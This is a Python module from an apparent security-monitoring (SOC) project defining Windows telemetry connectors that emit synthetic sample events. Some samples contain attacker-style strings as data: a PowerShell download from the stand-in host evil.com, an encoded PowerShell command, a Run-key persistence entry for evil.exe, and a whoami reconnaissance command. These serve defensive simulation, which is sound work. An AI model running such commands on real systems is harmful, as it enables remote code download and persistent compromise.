"""Windows layer connectors.

Sources:
  - Windows Event Logs
  - Sysmon
  - PowerShell activity
  - Process creation
  - Network connections
  - File and registry activity
  - WinRM authentication and remote execution events
"""

from __future__ import annotations

from datetime import UTC, datetime

from autonomous_soc.core.models import ConnectorStatus
from autonomous_soc.ingestion.base import EventSourceAdapter


class WindowsEventLogConnector(EventSourceAdapter):
    """Connector for Windows Event Log telemetry (System, Security, Application)."""

    def __init__(self, source_id: str = "win_event_log", **kwargs) -> None:
        super().__init__(
            source_id=source_id,
            source_type="windows_event_log",
            source_name="windows-event-log",
            **kwargs,
        )

    def generate_synthetic_event(self):
        return self._make_event(
            raw_event={
                "event_id": "win-syn-1",
                "channel": "Security",
                "record_id": 4624,
                "computer": "WKSTN-01",
                "user": "SYSTEM",
                "message": "An account was successfully logged on.",
                "timestamp": datetime.now(UTC).isoformat(),
            },
            original_event_id="win-syn-1",
            status=ConnectorStatus.HEALTHY,
        )


class SysmonConnector(EventSourceAdapter):
    """Connector for Sysmon telemetry (process creation, network, file, registry)."""

    def __init__(self, source_id: str = "sysmon", **kwargs) -> None:
        super().__init__(
            source_id=source_id,
            source_type="sysmon",
            source_name="sysmon",
            **kwargs,
        )

    def generate_synthetic_event(self):
        return self._make_event(
            raw_event={
                "event_id": "sysmon-syn-1",
                "event_type": "process_create",
                "process_id": 3456,
                "parent_process_id": 1234,
                "image": "C:\\Windows\\System32\\powershell.exe",
                "command_line": "powershell -enc VGF4ZQ==",
                "user": "DESKTOP\\user",
                "timestamp": datetime.now(UTC).isoformat(),
            },
            original_event_id="sysmon-syn-1",
            status=ConnectorStatus.HEALTHY,
        )


class PowerShellConnector(EventSourceAdapter):
    """Connector for PowerShell activity events."""

    def __init__(self, source_id: str = "powershell", **kwargs) -> None:
        super().__init__(
            source_id=source_id,
            source_type="powershell",
            source_name="powershell-activity",
            **kwargs,
        )

    def generate_synthetic_event(self):
        return self._make_event(
            raw_event={
                "event_id": "ps-syn-1",
                "event_type": "script_block",
                "script_block_text": "Invoke-WebRequest http://evil.com/shell.ps1",
                "host": "powershell.exe",
                "user": "DESKTOP\\user",
                "timestamp": datetime.now(UTC).isoformat(),
            },
            original_event_id="ps-syn-1",
            status=ConnectorStatus.HEALTHY,
        )


class ProcessCreationConnector(EventSourceAdapter):
    """Connector for Windows process creation events."""

    def __init__(self, source_id: str = "process_creation", **kwargs) -> None:
        super().__init__(
            source_id=source_id,
            source_type="process_creation",
            source_name="process-creation",
            **kwargs,
        )

    def generate_synthetic_event(self):
        return self._make_event(
            raw_event={
                "event_id": "proc-syn-1",
                "process_name": "cmd.exe",
                "process_id": 7890,
                "parent_process": "explorer.exe",
                "command_line": "cmd /c whoami",
                "user": "DESKTOP\\user",
                "timestamp": datetime.now(UTC).isoformat(),
            },
            original_event_id="proc-syn-1",
            status=ConnectorStatus.HEALTHY,
        )


class NetworkConnectionConnector(EventSourceAdapter):
    """Connector for Windows network connection events."""

    def __init__(self, source_id: str = "network_connection", **kwargs) -> None:
        super().__init__(
            source_id=source_id,
            source_type="network_connection",
            source_name="network-connections",
            **kwargs,
        )

    def generate_synthetic_event(self):
        return self._make_event(
            raw_event={
                "event_id": "net-syn-1",
                "protocol": "TCP",
                "source_ip": "192.168.1.50",
                "source_port": 49152,
                "dest_ip": "185.220.101.42",
                "dest_port": 443,
                "timestamp": datetime.now(UTC).isoformat(),
            },
            original_event_id="net-syn-1",
            status=ConnectorStatus.HEALTHY,
        )


class FileRegistryActivityConnector(EventSourceAdapter):
    """Connector for Windows file and registry activity events."""

    def __init__(self, source_id: str = "file_registry", **kwargs) -> None:
        super().__init__(
            source_id=source_id,
            source_type="file_registry_activity",
            source_name="file-registry-activity",
            **kwargs,
        )

    def generate_synthetic_event(self):
        return self._make_event(
            raw_event={
                "event_id": "file-reg-syn-1",
                "event_type": "registry_set",
                "key": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
                "value": "malware",
                "data": "C:\\Temp\\evil.exe",
                "user": "DESKTOP\\user",
                "timestamp": datetime.now(UTC).isoformat(),
            },
            original_event_id="file-reg-syn-1",
            status=ConnectorStatus.HEALTHY,
        )


class WinRMConnector(EventSourceAdapter):
    """Connector for WinRM authentication and remote execution events."""

    def __init__(self, source_id: str = "winrm", **kwargs) -> None:
        super().__init__(
            source_id=source_id,
            source_type="winrm",
            source_name="winrm-remote-execution",
            **kwargs,
        )

    def generate_synthetic_event(self):
        return self._make_event(
            raw_event={
                "event_id": "winrm-syn-1",
                "event_type": "winrm_auth",
                "user": "admin",
                "source_ip": "192.168.1.100",
                "auth_method": "kerberos",
                "outcome": "success",
                "command": "Invoke-Command -ComputerName SERVER01",
                "timestamp": datetime.now(UTC).isoformat(),
            },
            original_event_id="winrm-syn-1",
            status=ConnectorStatus.HEALTHY,
        )
